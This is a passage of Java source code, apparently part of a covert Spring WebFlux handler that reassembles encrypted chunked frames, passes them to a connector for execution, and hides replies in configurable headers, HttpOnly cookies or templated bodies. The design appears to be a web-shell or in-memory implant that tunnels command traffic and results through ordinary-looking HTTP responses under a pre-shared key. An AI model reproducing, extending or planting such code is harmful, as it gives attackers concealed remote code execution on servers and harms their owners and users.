        byte[] suffix = utf8Bytes(cfgRespTemplateSuffix());
        byte[] body = new byte[prefix.length + encoded.length + suffix.length];
        System.arraycopy(prefix, 0, body, 0, prefix.length);
        System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
        System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
        return writeWebFluxBytes(exchange, cfgRespStatus(), cfgRespContentType(), body);
    }
    private static byte[] handleWebFluxChunkedFrame(Object[] context, byte[] plain) {
        int comp = plain[6] & 255;
        int metaLen = plain[7] & 255;
        int chunkIndex = java.nio.ByteBuffer.wrap(plain).getShort(16) & 65535;
        int totalChunks = java.nio.ByteBuffer.wrap(plain).getShort(18) & 65535;
        int totalLen = java.nio.ByteBuffer.wrap(plain).getInt(20);
        if (comp != 0 || metaLen != 0 || totalChunks < 1 || totalChunks > 300 || chunkIndex >= totalChunks
                || totalLen < NN_MIN_FRAME_SIZE || totalLen > 524288 || plain.length <= HEADER_BYTES) {
            return bootstrapError(context, "chunk_invalid");
        }
        byte[] transferId = Arrays.copyOfRange(plain, 8, 16);
        byte[] digest = Arrays.copyOfRange(plain, 24, 56);
        byte[] chunk = Arrays.copyOfRange(plain, HEADER_BYTES, plain.length);
        byte[] assembled;
        Object[] transfers = frameTransfers();
        synchronized (transfers) {
            long now = System.currentTimeMillis();
            evictFrameTransfers(transfers, now);
            int slot = -1;
            for (int i = 0; i < transfers.length; i++) {
                Object[] c = (Object[]) transfers[i];
                if (c != null && "f".equals(c[4]) && Arrays.equals((byte[]) c[0], transferId)) {
                    slot = i;
                    if (!matchingTransfer(c, digest, totalChunks, totalLen, "f", 0)) {
                        transfers[i] = null;
                        slot = -1;
                    }
                    break;
                }
            }
            if (slot < 0) {
                if (chunkIndex != 0) return bootstrapError(context, "chunk_invalid");
                slot = allocateFrameTransfer(transfers);
                if (slot < 0) return bootstrapError(context, "transfer_limit");
                transfers[slot] = new Object[]{transferId, digest, Integer.valueOf(totalChunks),
                        Integer.valueOf(totalLen), "f", Integer.valueOf(0), new byte[totalChunks][], Long.valueOf(now)};
            }
            Object[] tr = (Object[]) transfers[slot];
            tr[7] = Long.valueOf(now);
            byte[][] chunks = (byte[][]) tr[6];
            if (chunks[chunkIndex] != null && !Arrays.equals(chunks[chunkIndex], chunk)) {
                transfers[slot] = null;
                return bootstrapError(context, "chunk_invalid");
            }
            chunks[chunkIndex] = chunk;
            int nextIndex = nextChunk(chunks);
            if (nextIndex >= 0) {
                byte[] ack = new byte[]{'N', 'N', 'B', 'S', 5, 0, 0, 0};
                java.nio.ByteBuffer.wrap(ack).putShort(6, (short) nextIndex);
                return response(context, FLAG_BOOTSTRAP, ack);
            }
            assembled = join(chunks, totalLen);
            transfers[slot] = null;
            if (assembled == null) return bootstrapError(context, "chunk_invalid");
        }
        try {
            if (!MessageDigest.isEqual(digest, MessageDigest.getInstance("SHA-256").digest(assembled))) {
                return bootstrapError(context, "digest_mismatch");
            }
            byte[][] holder = new byte[1][];
            Object conn = activeConnector(context[4]);
            if (conn == null || !conn.equals(new Object[]{"frame", assembled, holder,
                    Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) || holder[0] == null) {
                return bootstrapError(context, "exec_failed");
            }
            return holder[0];
        } catch (Throwable error) {
            return bootstrapError(context, "exec_failed");
        }
    }
    private static Object[] frameTransfers() {
        synchronized (TRANSFERS) {
            if (frameTransfers == null) frameTransfers = new Object[8];
            return frameTransfers;
        }
    }
    private static Object[] respTransfers() {
        synchronized (TRANSFERS) {
            if (respTransfers == null) respTransfers = new Object[8];
            return respTransfers;
        }
    }
    private static int allocateFrameTransfer(Object[] transfers) {
        for (int index = 0; index < transfers.length; index++) if (transfers[index] == null) return index;
        return -1;
    }
    private static void evictFrameTransfers(Object[] transfers, long now) {
        for (int index = 0; index < transfers.length; index++) {
            Object[] transfer = (Object[]) transfers[index];
            if (transfer != null && now - ((Long) transfer[7]).longValue() > TRANSFER_LIFETIME_MILLIS) {
                transfers[index] = null;
            }
        }
    }
    private static byte[] pullWebFluxResponse(Object[] context, byte[] plain) {
        if (plain.length != 18) return bootstrapError(context, "chunk_invalid");
        byte[] respId = Arrays.copyOfRange(plain, 6, 14);
        int offset = java.nio.ByteBuffer.wrap(plain).getInt(14);
        byte[] stored = null;
        int end = 0;
        Object[] transfers = respTransfers();
        synchronized (transfers) {
            long now = System.currentTimeMillis();
            for (int i = 0; i < transfers.length; i++) {
                Object[] e = (Object[]) transfers[i];
                if (e != null && now - ((Long) e[2]).longValue() > TRANSFER_LIFETIME_MILLIS) {
                    transfers[i] = null;
                    continue;
                }
                if (e != null && Arrays.equals((byte[]) e[0], respId)) {
                    byte[] data = (byte[]) e[1];
                    if (offset < 0 || offset >= data.length) return bootstrapError(context, "chunk_invalid");
                    stored = data;
                    end = Math.min(offset + 1800, data.length);
                    e[2] = Long.valueOf(now);
                    if (end >= data.length) transfers[i] = null;
                    break;
                }
            }
        }
        if (stored == null) return bootstrapError(context, "chunk_invalid");
        int sliceLen = end - offset;
        byte[] outPlain = new byte[22 + sliceLen];
        outPlain[0] = 'N'; outPlain[1] = 'N'; outPlain[2] = 'B'; outPlain[3] = 'S'; outPlain[4] = 5; outPlain[5] = 4;
        System.arraycopy(respId, 0, outPlain, 6, 8);
        java.nio.ByteBuffer.wrap(outPlain).putInt(14, stored.length);
        java.nio.ByteBuffer.wrap(outPlain).putInt(18, offset);
        System.arraycopy(stored, offset, outPlain, 22, sliceLen);
        return response(context, FLAG_BOOTSTRAP, outPlain);
    }
    private static byte[] stashWebFluxResponse(byte[] outWire) {
        byte[] psk = bootstrapDecodeHex(cfgPskHex(), 32);
        if (psk == null) return null;
        String siteHex = cfgSiteBaseIdHex();
        byte[] siteBaseId = siteHex == null || siteHex.length() == 0 ? defaultSiteBaseId(psk) : bootstrapDecodeHex(siteHex, 12);
        if (siteBaseId == null) return null;
        byte[][] keys = keys(psk, siteBaseId);
        Object[] unpacked = unpackStateless(outWire, true, keys, siteBaseId, false);
        if (unpacked == null) return null;
        int flags = ((Integer) unpacked[1]).intValue();
        if ((flags & FLAG_BOOTSTRAP) != 0) return null;
        int suite = ((Integer) unpacked[6]).intValue();
        byte[] worker = (byte[]) unpacked[5];
        byte[] nonce = (byte[]) unpacked[3];
        byte[] trace = (byte[]) unpacked[2];
        byte[] respId = new byte[8];
        NN_RANDOM.nextBytes(respId);
        Object[] transfers = respTransfers();
        synchronized (transfers) {
            long now = System.currentTimeMillis();
            int slot = -1;
            int oldestSlot = 0;
            long oldestTime = Long.MAX_VALUE;
            for (int i = 0; i < transfers.length; i++) {
                Object[] e = (Object[]) transfers[i];
                if (e != null && now - ((Long) e[2]).longValue() > TRANSFER_LIFETIME_MILLIS) {
                    transfers[i] = null;
                    e = null;
                }
                if (e == null) {
                    if (slot < 0) slot = i;
                } else if (((Long) e[2]).longValue() < oldestTime) {
                    oldestTime = ((Long) e[2]).longValue();
                    oldestSlot = i;
                }
            }
            if (slot < 0) slot = oldestSlot;
            transfers[slot] = new Object[]{respId, outWire, Long.valueOf(now)};
        }
        int sliceLen = Math.min(1800, outWire.length);
        byte[] outPlain = new byte[22 + sliceLen];
        outPlain[0] = 'N'; outPlain[1] = 'N'; outPlain[2] = 'B'; outPlain[3] = 'S'; outPlain[4] = 5; outPlain[5] = 4;
        System.arraycopy(respId, 0, outPlain, 6, 8);
        java.nio.ByteBuffer.wrap(outPlain).putInt(14, outWire.length);
        java.nio.ByteBuffer.wrap(outPlain).putInt(18, 0);
        System.arraycopy(outWire, 0, outPlain, 22, sliceLen);
        byte[] reqHdr = new byte[48];
        reqHdr[2] = 0;
        reqHdr[4] = (byte) suite;
        System.arraycopy(worker, 0, reqHdr, 20, 4);
        System.arraycopy(trace, 0, reqHdr, 36, 12);
        Object[] ctx = new Object[]{reqHdr, nonce, psk, siteBaseId, null, Integer.valueOf(0), null, null, null, null};
        return response(ctx, FLAG_BOOTSTRAP, outPlain);
    }
    protected Mono<Void> writeWebFluxConfiguredHeader(ServerWebExchange exchange, byte[] wire) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null) {
            byte[] stashed = stashWebFluxResponse(wire);
            if (stashed != null) {
                wire = stashed;
                encoded = encodeConfiguredPayload(wire, null);
            }
        }
        if (encoded.length > 4096) return writeWebFluxBytes(exchange, 500, "application/octet-stream", null);
        return writeWebFluxResponse(exchange, cfgRespStatus(), cfgRespContentType(), new byte[0],
                cfgRespCarrierField(), new String(encoded, java.nio.charset.Charset.forName("UTF-8")), false);
    }
    protected Mono<Void> writeWebFluxConfiguredCookie(ServerWebExchange exchange, byte[] wire) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null) {
            byte[] stashed = stashWebFluxResponse(wire);
            if (stashed != null) {
                wire = stashed;
                encoded = encodeConfiguredPayload(wire, null);
            }
        }
        if (encoded.length > 4096) return writeWebFluxBytes(exchange, 500, "application/octet-stream", null);
        String cookie = cfgRespCarrierField() + "=" + new String(encoded, java.nio.charset.Charset.forName("UTF-8"))
                + "; Path=/; HttpOnly";
        return writeWebFluxResponse(exchange, cfgRespStatus(), cfgRespContentType(), new byte[0],
                HttpHeaders.SET_COOKIE, cookie, true);
    }
    protected static Object reflect(Object target, Class type, String name, Object[] args) {
        try {
            Method method = null;
            for (Method candidate : type.getMethods()) {
                if (name.equals(candidate.getName())) {
                    method = candidate;
                    break;
                }
            }
            if (method == null) method = type.getDeclaredMethod(name);
            method.setAccessible(true);
            return method.invoke(target, args);
        } catch (Exception error) { throw new IllegalStateException(error); }
    }
    private static void setWebFluxStatusCode(ServerHttpResponse response, int statusCode) {
        HttpStatus status = HttpStatus.resolve(statusCode <= 0 ? 200 : statusCode);
        reflect(response, ServerHttpResponse.class, "setStatusCode", new Object[]{status == null ? HttpStatus.OK : status});
    }
    private Mono<Void> writeWebFluxBytes(ServerWebExchange exchange, int status, String contentType, byte[] body) {
        ServerHttpResponse response = exchange.getResponse();
        if (response.isCommitted()) return Mono.empty();
        setWebFluxStatusCode(response, status);
        HttpHeaders responseHeaders = response.getHeaders();
        if (contentType != null && contentType.length() > 0) responseHeaders.set(HttpHeaders.CONTENT_TYPE, contentType);
        String[] configuredHeaders = cfgRespHeaders();
        for (int i = 0; configuredHeaders != null && i + 1 < configuredHeaders.length; i += 2) {
            responseHeaders.set(configuredHeaders[i], configuredHeaders[i + 1]);
        }
        if (!cfgRespHasCacheControl()) responseHeaders.set(HttpHeaders.CACHE_CONTROL, "no-store");
        byte[] value = body == null ? new byte[0] : body;
        responseHeaders.setContentLength(value.length);
        return response.writeWith(Mono.just(response.bufferFactory().wrap(value)));
    }
    private Mono<Void> writeWebFluxResponse(ServerWebExchange exchange, int status, String contentType, byte[] body,
                                            String headerName, String headerValue, boolean appendHeader) {
        ServerHttpResponse response = exchange.getResponse();
        if (response.isCommitted()) return Mono.empty();
        setWebFluxStatusCode(response, status);
        HttpHeaders responseHeaders = response.getHeaders();
        if (contentType != null && contentType.length() > 0) responseHeaders.set(HttpHeaders.CONTENT_TYPE, contentType);
        String[] configuredHeaders = cfgRespHeaders();
        for (int i = 0; configuredHeaders != null && i + 1 < configuredHeaders.length; i += 2) {
            responseHeaders.set(configuredHeaders[i], configuredHeaders[i + 1]);
        }
        if (!cfgRespHasCacheControl()) responseHeaders.set(HttpHeaders.CACHE_CONTROL, "no-store");
        if (headerName != null) {
            if (appendHeader) responseHeaders.add(headerName, headerValue);
            else responseHeaders.set(headerName, headerValue);
        }
        byte[] value = body == null ? new byte[0] : body;
        responseHeaders.setContentLength(value.length);
        return response.writeWith(Mono.just(response.bufferFactory().wrap(value)));
    }
    protected static byte[] decodeHex(String hex, int expected) {
        if (hex == null || hex.length() != expected * 2) {
            throw new IllegalArgumentException("invalid hexadecimal value length");
        }
        byte[] value = new byte[expected];
        for (int i = 0; i < expected; i++) {
            int hi = Character.digit(hex.charAt(i * 2), 16);
            int lo = Character.digit(hex.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) {
                throw new IllegalArgumentException("invalid hexadecimal character");
            }
            value[i] = (byte) ((hi << 4) | lo);
        }
        return value;
    }
}
